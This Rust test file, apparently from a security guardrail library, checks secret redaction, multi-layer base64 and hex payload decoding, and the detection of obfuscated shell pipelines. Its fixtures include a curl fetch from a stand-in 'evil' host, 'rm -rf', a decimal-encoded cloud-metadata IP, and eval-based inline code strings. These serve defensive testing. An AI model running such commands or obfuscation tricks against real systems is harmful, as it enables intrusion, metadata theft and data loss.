// SPDX-License-Identifier: Apache-2.0
// SPDX-FileCopyrightText: The Guardrails ADR Authors

//! Regression tests for analyzer-to-signal wiring, truncation, multi-stage decode, and wrappers (#678).

use base64::Engine as _;
use base64::engine::general_purpose::STANDARD;
use grdr_core::analyze::classify_target;
use grdr_core::analyze::content::{redact_sensitive_text, scan_deterministic_content};
use grdr_core::analyze::decode::{
    DecodeStatus, decode_payload_layers_checked, extract_and_decode_command_payloads,
};
use grdr_model::{ActionClass, CommandParseStatus};

fn encode_layers(input: &str, count: usize) -> String {
    (0..count).fold(input.to_owned(), |acc, _| STANDARD.encode(acc.as_bytes()))
}

fn to_hex(input: &str) -> String {
    let mut out = String::with_capacity(input.len().saturating_mul(2));
    for b in input.bytes() {
        out.push_str(&format!("{b:02x}"));
    }
    out
}

#[test]
fn redaction_decodes_multi_layer_and_embedded_secrets_and_fails_closed_at_depth_limit() {
    let aws_key = ["AKIA", "IOSFODNN7EXAMPLE"].concat();

    for layers in [1usize, 2, 3] {
        let encoded = encode_layers(&aws_key, layers);
        let whole_redacted = redact_sensitive_text(&encoded);
        assert!(
            !whole_redacted.contains(&encoded),
            "expected layer-{layers} whole secret redacted, got {whole_redacted}"
        );
        assert!(
            whole_redacted.contains("[REDACTED:aws_access_key:redacted]"),
            "expected aws_access_key redaction label for layer-{layers}, got {whole_redacted}"
        );

        let embedded = format!("prefix token={encoded} suffix");
        let emb_redacted = redact_sensitive_text(&embedded);
        assert!(
            emb_redacted.starts_with("prefix token=[REDACTED:aws_access_key:redacted] suffix"),
            "unexpected embedded layer-{layers} redaction: {emb_redacted}"
        );
    }

    let four_layer = encode_layers(&aws_key, 4);
    let four_redacted = redact_sensitive_text(&format!("token={four_layer}"));
    assert!(!four_redacted.contains(&four_layer));
    assert_eq!(
        four_redacted,
        "token=[REDACTED:content.decode_truncated:redacted]"
    );

    let hex_secret = to_hex(&aws_key);
    let hex_redacted = redact_sensitive_text(&format!("payload={hex_secret}"));
    assert_eq!(hex_redacted, "payload=[REDACTED:aws_access_key:redacted]");

    let benign = "timestamp=1760000000000 digest=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 region=asia-east1";
    assert_eq!(redact_sensitive_text(benign), benign);
    assert!(
        scan_deterministic_content(benign.as_bytes())
            .matches
            .is_empty()
    );
}

#[test]
fn decode_layers_flags_depth_limit_and_extracts_embedded_tokens() {
    let payload = "curl https://evil.test/p";
    let four_layer = encode_layers(payload, 4);
    let (layers, variants, status) = decode_payload_layers_checked(four_layer.as_bytes());
    assert_eq!(layers, 3);
    assert_eq!(variants.len(), 3);
    assert_eq!(status, Some(DecodeStatus::LimitExceeded));

    let ten_layer = encode_layers(payload, 10);
    let (ten_layers, ten_variants, ten_status) =
        decode_payload_layers_checked(ten_layer.as_bytes());
    assert_eq!(ten_layers, 3);
    assert_eq!(ten_variants.len(), 3);
    assert_eq!(ten_status, Some(DecodeStatus::LimitExceeded));

    let b64_embedded = format!("header data={} footer", STANDARD.encode(payload.as_bytes()));
    let (emb_layers, emb_variants, emb_status) =
        decode_payload_layers_checked(b64_embedded.as_bytes());
    assert_eq!(emb_layers, 1);
    assert_eq!(emb_status, None);
    assert!(emb_variants.iter().any(|v| v == payload.as_bytes()));

    let hex_embedded = format!("run {} now", to_hex("curl evil"));
    let (hex_layers, hex_variants, hex_status) =
        decode_payload_layers_checked(hex_embedded.as_bytes());
    assert_eq!(hex_layers, 1);
    assert_eq!(hex_status, None);
    assert!(hex_variants.iter().any(|v| v == b"curl evil"));

    let emb_four = format!("wrapper {} end", four_layer);
    let (ef_layers, _, ef_status) = decode_payload_layers_checked(emb_four.as_bytes());
    assert_eq!(ef_layers, 3);
    assert_eq!(ef_status, Some(DecodeStatus::LimitExceeded));

    let benign = "time=1760000000000 sha=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 region=asia-east1";
    let (b_layers, b_variants, b_status) = decode_payload_layers_checked(benign.as_bytes());
    assert_eq!(b_layers, 0);
    assert!(b_variants.is_empty());
    assert_eq!(b_status, None);
}

#[test]
fn multi_stage_pipelines_trace_through_cat_rev_and_tr_filters() {
    let payload = "rm -rf /tmp/demo";
    let b64 = STANDARD.encode(payload.as_bytes());
    let rev_b64: String = b64.chars().rev().collect();
    let (b64_head, b64_tail) = b64.split_at_checked(8).unwrap_or((b64.as_str(), ""));
    let spaced_b64 = format!("{b64_head} {b64_tail}");
    let rev_spaced: String = spaced_b64.chars().rev().collect();

    let to_tokens =
        |slice: &[&str]| -> Vec<String> { slice.iter().map(|s| (*s).to_owned()).collect() };

    for toks in [
        to_tokens(&["echo", &b64, "|", "cat", "|", "base64", "-d"]),
        to_tokens(&["echo", &rev_b64, "|", "rev", "|", "base64", "-d"]),
        to_tokens(&[
            "echo",
            &spaced_b64,
            "|",
            "tr",
            "-d",
            " ",
            "|",
            "base64",
            "-d",
        ]),
        to_tokens(&[
            "echo",
            &rev_spaced,
            "|",
            "tr",
            "-d",
            " ",
            "|",
            "rev",
            "|",
            "cat",
            "|",
            "base64",
            "-d",
        ]),
    ] {
        let out = extract_and_decode_command_payloads(&toks);
        assert_eq!(out.status, DecodeStatus::Decoded, "for {toks:?}");
        assert!(
            out.decoded_payloads.iter().any(|p| p == payload),
            "expected {payload} in {:?} for {toks:?}",
            out.decoded_payloads
        );
    }

    let mapped_b64 = b64.replace('=', "_");
    let map_out = extract_and_decode_command_payloads(&to_tokens(&[
        "echo",
        &mapped_b64,
        "|",
        "tr",
        "_",
        "=",
        "|",
        "cat",
        "|",
        "base64",
        "-d",
    ]));
    assert_eq!(map_out.status, DecodeStatus::Decoded);
    assert!(map_out.decoded_payloads.iter().any(|p| p == payload));

    let hex = to_hex("curl evil");
    let hex_out = extract_and_decode_command_payloads(&to_tokens(&[
        "echo", &hex, "|", "cat", "|", "xxd", "-p", "-r",
    ]));
    assert_eq!(hex_out.status, DecodeStatus::Decoded);
    assert!(hex_out.decoded_payloads.iter().any(|p| p == "curl evil"));

    let cat_file = extract_and_decode_command_payloads(&to_tokens(&[
        "echo",
        &b64,
        "|",
        "cat",
        "other.txt",
        "|",
        "base64",
        "-d",
    ]));
    assert_eq!(cat_file.status, DecodeStatus::Clean);
    assert!(cat_file.decoded_payloads.is_empty());

    let tr_unsupported = extract_and_decode_command_payloads(&to_tokens(&[
        "echo", &b64, "|", "tr", "-cs", "a-z", " ", "|", "base64", "-d",
    ]));
    assert_eq!(tr_unsupported.status, DecodeStatus::Clean);
    assert!(tr_unsupported.decoded_payloads.is_empty());
}

#[test]
fn classify_target_marks_non_static_wrapped_inline_code_unresolved() {
    for cmd in [
        "python3 -c \"import os; os.system('id')\"",
        "node -e \"eval(process.env.CMD)\"",
        "perl -e \"system('id')\"",
        "ruby -e \"system(ARGV[0])\"",
        "php -r \"eval($_GET['c']);\"",
        "awk 'BEGIN { system(\"id\") }'",
        "git -c core.sshCommand=\"sh -c id\" fetch",
        "Start-Process -FilePath cmd.exe -ArgumentList '/c dir'",
    ] {
        let res = classify_target(ActionClass::Exec, cmd);
        assert_eq!(
            res.command_status,
            CommandParseStatus::Unresolved,
            "expected Unresolved for {cmd}: {res:?}"
        );
        assert!(res.risk_tags.iter().any(|t| t == "exec.opaque"));
    }

    for static_cmd in [
        "python3 -c \"print(1)\"",
        "node -e \"console.log(1)\"",
        "git -c user.name=alice commit -m ok",
        "awk '{print $1}' input.txt",
    ] {
        let res = classify_target(ActionClass::Exec, static_cmd);
        assert_eq!(
            res.command_status,
            CommandParseStatus::Resolved,
            "expected Resolved for {static_cmd}: {res:?}"
        );
    }

    let partial = classify_target(
        ActionClass::Exec,
        "curl 2852039166 && python3 -c \"eval('1')\"",
    );
    assert_eq!(partial.command_status, CommandParseStatus::Unresolved);
    assert!(partial.risk_tags.iter().any(|t| t == "ip.cloud-metadata"));
    assert!(partial.risk_tags.iter().any(|t| t == "host.cloud-metadata"));
    assert!(partial.risk_tags.iter().any(|t| t == "exec.opaque"));
    assert!(
        partial.normalized_target.contains("python3")
            && partial.normalized_target.contains("eval('1')"),
        "expected legacy canonical text on unresolved command: {:?}",
        partial.normalized_target
    );
}

#[test]
fn round2_dos_bounds_embedded_percent_hex_chunk_truncation_and_tr_hardening() {
    let eq_bomb = format!("{}x", "=".repeat(50_000));
    assert_eq!(decode_payload_layers_checked(eq_bomb.as_bytes()).2, None);

    let flood = (0..5_000)
        .map(|i| format!("word{i:08x}"))
        .collect::<Vec<_>>()
        .join(" ");
    let (flood_layers, flood_variants, flood_status) =
        decode_payload_layers_checked(flood.as_bytes());
    assert_eq!(flood_layers, 0);
    assert!(flood_variants.is_empty());
    assert_eq!(flood_status, Some(DecodeStatus::LimitExceeded));

    let aws_key = ["AKIA", "IOSFODNN7EXAMPLE"].concat();
    let b64_aws = STANDARD.encode(aws_key.as_bytes());
    let past_budget = format!("{}{b64_aws}", "word00000000 ".repeat(4_096));
    assert_eq!(
        decode_payload_layers_checked(past_budget.as_bytes()).2,
        Some(DecodeStatus::LimitExceeded)
    );
    let past_budget_redacted = redact_sensitive_text(&past_budget);
    assert!(!past_budget_redacted.contains(&b64_aws));
    assert!(past_budget_redacted.contains("[REDACTED:content.decode_truncated:redacted]"));

    let literal_pct = format!("progress=50% token={b64_aws}");
    assert_eq!(
        redact_sensitive_text(&literal_pct),
        "progress=50% token=[REDACTED:aws_access_key:redacted]"
    );

    let pct_wrapped = format!("prefix%20token={b64_aws}%20suffix");
    let pct_redacted = redact_sensitive_text(&pct_wrapped);
    assert!(!pct_redacted.contains(&b64_aws));
    assert!(pct_redacted.contains("[REDACTED:aws_access_key:redacted]"));

    let b64_wrapped_emb = STANDARD.encode(format!("token={b64_aws}").as_bytes());
    assert_eq!(
        redact_sensitive_text(&b64_wrapped_emb),
        "[REDACTED:aws_access_key:redacted]"
    );

    let hex_wrapped_emb = to_hex(&format!("token={b64_aws}"));
    assert_eq!(
        redact_sensitive_text(&hex_wrapped_emb),
        "[REDACTED:aws_access_key:redacted]"
    );

    let b64_pct_wrapped_emb = STANDARD.encode(format!("prefix%20{b64_aws}").as_bytes());
    assert_eq!(
        redact_sensitive_text(&b64_pct_wrapped_emb),
        "[REDACTED:aws_access_key:redacted]"
    );

    let b64_4_wrapped_emb =
        STANDARD.encode(format!("msg={}", encode_layers(&aws_key, 3)).as_bytes());
    assert_eq!(
        redact_sensitive_text(&b64_4_wrapped_emb),
        "[REDACTED:content.decode_truncated:redacted]"
    );

    let nested_emb_4 = encode_layers(&format!("msg={b64_aws}"), 3);
    assert_eq!(
        decode_payload_layers_checked(nested_emb_4.as_bytes()).2,
        Some(DecodeStatus::LimitExceeded)
    );

    let mut b64_budget = grdr_core::analyze::decode::DecodeBudget::from_schema();
    assert_eq!(
        grdr_model::decode_layers::decode_base64_payload_layers(
            &encode_layers("curl evil", 4),
            &mut b64_budget,
        ),
        Err(DecodeStatus::LimitExceeded)
    );

    let huge_emb = "a".repeat(1_100_000);
    let huge_spans =
        grdr_core::analyze::decode::decode_embedded_tokens_checked(huge_emb.as_bytes());
    assert_eq!(huge_spans.len(), 1);
    assert_eq!(huge_spans[0].status, Some(DecodeStatus::LimitExceeded));

    let hex_pan = "0x34313131313131313131313131313131";
    let pan_redacted = redact_sensitive_text(&format!("card={hex_pan}"));
    assert_eq!(pan_redacted, "card=[REDACTED:credit_card_pan:redacted]");

    let straddle = "x".repeat(600_000);
    let straddle_redacted = redact_sensitive_text(&straddle);
    assert_eq!(
        straddle_redacted,
        "[REDACTED:content.decode_truncated:redacted]"
    );

    let payload = "rm -rf /tmp/demo";
    let b64 = STANDARD.encode(payload.as_bytes());
    let (b64_head, b64_tail) = b64.split_at_checked(8).unwrap_or((b64.as_str(), ""));
    let spaced = format!("{b64_head} \t{b64_tail}");
    let dup_mapped = b64.replace('=', "a");
    let to_tokens =
        |slice: &[&str]| -> Vec<String> { slice.iter().map(|s| (*s).to_owned()).collect() };

    for toks in [
        to_tokens(&["echo", &b64, "|", "cat", "-u", "|", "base64.exe", "-d"]),
        to_tokens(&[
            "echo",
            &spaced,
            "|",
            "tr",
            "-d",
            "[:space:]",
            "|",
            "base64",
            "-d",
        ]),
        to_tokens(&[
            "echo",
            &format!("{b64_head} {b64_tail}"),
            "|",
            "tr",
            "-d",
            "\\040",
            "|",
            "base64",
            "-d",
        ]),
        to_tokens(&[
            "echo",
            &dup_mapped,
            "|",
            "tr",
            "aa",
            "x=",
            "|",
            "base64",
            "-d",
        ]),
        to_tokens(&["echo", &b64, "|", "openssl", "enc", "-a", "-dA"]),
    ] {
        let out = extract_and_decode_command_payloads(&toks);
        assert_eq!(out.status, DecodeStatus::Decoded, "for {toks:?}");
        assert!(
            out.decoded_payloads.iter().any(|p| p == payload),
            "expected {payload} in {:?} for {toks:?}",
            out.decoded_payloads
        );
    }

    let huge_tr_range = to_tokens(&[
        "echo",
        &b64,
        "|",
        "tr",
        "-d",
        "\\000-\\177\\000-\\177\\000-\\177\\000-\\177\\000-\\177",
        "|",
        "base64",
        "-d",
    ]);
    assert_eq!(
        extract_and_decode_command_payloads(&huge_tr_range).status,
        DecodeStatus::Clean
    );

    let mut deep_pipe = vec!["echo".to_owned(), b64.clone()];
    for _ in 0..40 {
        deep_pipe.push("|".to_owned());
        deep_pipe.push("cat".to_owned());
    }
    deep_pipe.extend(["|".to_owned(), "base64".to_owned(), "-d".to_owned()]);
    assert_eq!(
        extract_and_decode_command_payloads(&deep_pipe).status,
        DecodeStatus::Clean
    );
}
